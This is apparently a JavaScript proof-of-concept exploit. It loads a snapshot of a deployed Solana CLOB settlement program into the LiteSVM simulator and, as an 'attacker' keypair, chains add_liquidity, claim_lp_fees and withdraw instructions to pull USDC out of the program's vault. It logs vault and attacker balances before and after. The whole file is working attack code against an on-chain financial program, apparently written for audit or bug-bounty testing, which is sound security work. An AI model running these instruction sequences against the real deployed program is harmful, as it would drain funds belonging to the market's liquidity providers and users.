const fs = require('fs');
const l = require('litesvm');
const kit = require('@solana/kit');
const { PublicKey, Keypair } = require('@solana/web3.js');
const PROGRAM = 'EJMhw3BibsxMj8az8DsE1D8qUpUDyPSssX2tKpWQ3jeM';
const TOKEN = 'TokenkegQfeZyiNwAJbNbGKPFXCWuBvf9Ss623VQ5DA';
const SYSTEM = '11111111111111111111111111111111';
const PV = new PublicKey(PROGRAM);
const DISC = { add_liquidity:[181,157,89,67,143,182,52,72], claim_lp_fees:[72,86,212,142,60,38,74,75], withdraw:[183,18,70,156,148,109,161,34] };
const ROLE=[kit.AccountRole.READONLY,kit.AccountRole.WRITABLE,kit.AccountRole.READONLY_SIGNER,kit.AccountRole.WRITABLE_SIGNER];
const role=(s,w)=>ROLE[(s?2:0)+(w?1:0)];
function u64(n){const b=Buffer.alloc(8);b.writeBigUInt64LE(BigInt(n));return b;}
function b32(s){return new PublicKey(s).toBuffer();}
function setTokenAccount(svm,addr,mint,owner,amount){const b=Buffer.alloc(165);b32(mint).copy(b,0);b32(owner).copy(b,32);b.writeBigUInt64LE(BigInt(amount),64);b[108]=1;svm.setAccount({address:addr,data:new Uint8Array(b),executable:false,lamports:2039280n,programAddress:TOKEN,space:165n});}
function tokenAmount(svm,addr){const a=svm.getAccount(addr);if(!a||!a.exists)return null;return Buffer.from(a.data).readBigUInt64LE(64);}
async function sendIx(svm,payer,ix){svm.expireBlockhash();const msg=await kit.pipe(kit.createTransactionMessage({version:0}),tx=>kit.setTransactionMessageFeePayerSigner(payer,tx),tx=>svm.setTransactionMessageLifetimeUsingLatestBlockhash(tx),tx=>kit.appendTransactionMessageInstruction(ix,tx),tx=>kit.signTransactionMessageWithSigners(tx));let res;try{res=svm.sendTransaction(msg);}catch(e){return{ok:false,exc:String(e),logs:[]};}if(res instanceof l.FailedTransactionMetadata)return{ok:false,err:String(res.err()),logs:res.meta().logs?res.meta().logs():[]};return{ok:true,logs:res.logs?res.logs():[]};}
(async()=>{
  const snapshot=JSON.parse(fs.readFileSync('/tmp/opencode/daejin/fresh_snapshot.json','utf8'));
  const svm=new l.LiteSVM().withTransactionHistory(0n).withSigverify(false);
  svm.addProgramFromFile(PROGRAM,'/tmp/opencode/daejin/clob_settlement_deployed.so');
  for(const [name,a] of Object.entries(snapshot.accounts)){
    const raw=Buffer.from(a.data_b64,'base64');
    svm.setAccount({address:a.address,data:new Uint8Array(raw),executable:a.executable,lamports:BigInt(a.lamports),programAddress:a.owner,space:BigInt(raw.length)});
  }
  const market=new PublicKey(snapshot.accounts.market.address);
  const vault=new PublicKey(snapshot.accounts.vault.address);
  const amm=new PublicKey(snapshot.accounts.amm.address);
  const mint=new PublicKey(snapshot.accounts.mint.address);
  const config=new PublicKey(snapshot.accounts.config.address);
  const [gate]=PublicKey.findProgramAddressSync([Buffer.from('clob_gate'),market.toBuffer()],PV);
  const attacker=await kit.generateKeyPairSigner();
  const attackerPk=new PublicKey(attacker.address);
  const [allowed]=PublicKey.findProgramAddressSync([Buffer.from('clob_allow'),market.toBuffer(),attackerPk.toBuffer()],PV);
  svm.airdrop(attacker.address,10000000000n);
  const attackerUsdc=Keypair.generate().publicKey;
  setTokenAccount(svm,attackerUsdc.toBase58(),mint.toBase58(),attacker.address,100000000);
  const [lpPosition]=PublicKey.findProgramAddressSync([Buffer.from('clob_lp'),market.toBuffer(),attackerPk.toBuffer()],PV);
  const [lpClobPosition]=PublicKey.findProgramAddressSync([Buffer.from('clob_position'),market.toBuffer(),attackerPk.toBuffer()],PV);
  console.log('start vault',tokenAmount(svm,vault.toBase58()).toString(),'attackerUsdc',tokenAmount(svm,attackerUsdc.toBase58()).toString());
  const LP_AMOUNT=50000000n;
  const addIx={programAddress:PROGRAM,accounts:[
    {address:market.toBase58(),role:role(false,true)},{address:attacker.address,role:role(true,true)},
    {address:attackerUsdc.toBase58(),role:role(false,true)},{address:vault.toBase58(),role:role(false,true)},
    {address:amm.toBase58(),role:role(false,true)},{address:lpPosition.toBase58(),role:role(false,true)},
    {address:TOKEN,role:role(false,false)},{address:SYSTEM,role:role(false,false)},
    {address:config.toBase58(),role:role(false,false)},{address:gate.toBase58(),role:role(false,false)},
    {address:allowed.toBase58(),role:role(false,false)}],data:new Uint8Array([...DISC.add_liquidity,...u64(LP_AMOUNT)])};
  const r1=await sendIx(svm,attacker,addIx);
  console.log('add_liquidity ok=',r1.ok,r1.err||r1.exc,(r1.logs||[]).slice(-4));
  const lpAcc=svm.getAccount(lpPosition.toBase58());
  if(lpAcc&&lpAcc.exists){
    const d=Buffer.from(lpAcc.data);
    console.log('lpPosition len',d.length,'raw',d.toString('hex'));
    for(let off=0;off+8<=d.length;off+=8) console.log('lpPos off',off,'u64',d.readBigUInt64LE(off));
  }
  const claimIx={programAddress:PROGRAM,accounts:[
    {address:market.toBase58(),role:role(false,true)},{address:attacker.address,role:role(true,true)},
    {address:lpPosition.toBase58(),role:role(false,true)},{address:lpClobPosition.toBase58(),role:role(false,true)},
    {address:SYSTEM,role:role(false,false)}],data:new Uint8Array(DISC.claim_lp_fees)};
  const r2=await sendIx(svm,attacker,claimIx);
  console.log('claim ok=',r2.ok,r2.err||r2.exc,(r2.logs||[]).slice(-4));
  let credited=null;try{credited=Buffer.from(svm.getAccount(lpClobPosition.toBase58()).data).readBigUInt64LE(8+32+32);}catch(e){}
  console.log('credited=',credited&&credited.toString());
  if(credited&&credited>0n){
    const wIx={programAddress:PROGRAM,accounts:[
      {address:market.toBase58(),role:role(false,false)},{address:lpClobPosition.toBase58(),role:role(false,true)},
      {address:vault.toBase58(),role:role(false,true)},{address:attackerUsdc.toBase58(),role:role(false,true)},
      {address:attacker.address,role:role(true,true)},{address:TOKEN,role:role(false,false)}],
      data:new Uint8Array([...DISC.withdraw,...u64(credited)])};
    const r3=await sendIx(svm,attacker,wIx);
    console.log('withdraw ok=',r3.ok,r3.err||r3.exc,(r3.logs||[]).slice(-4));
  }
  console.log('end vault',tokenAmount(svm,vault.toBase58()).toString(),'attackerUsdc',tokenAmount(svm,attackerUsdc.toBase58()).toString());
})().catch(e=>{console.error(e);process.exit(1);});
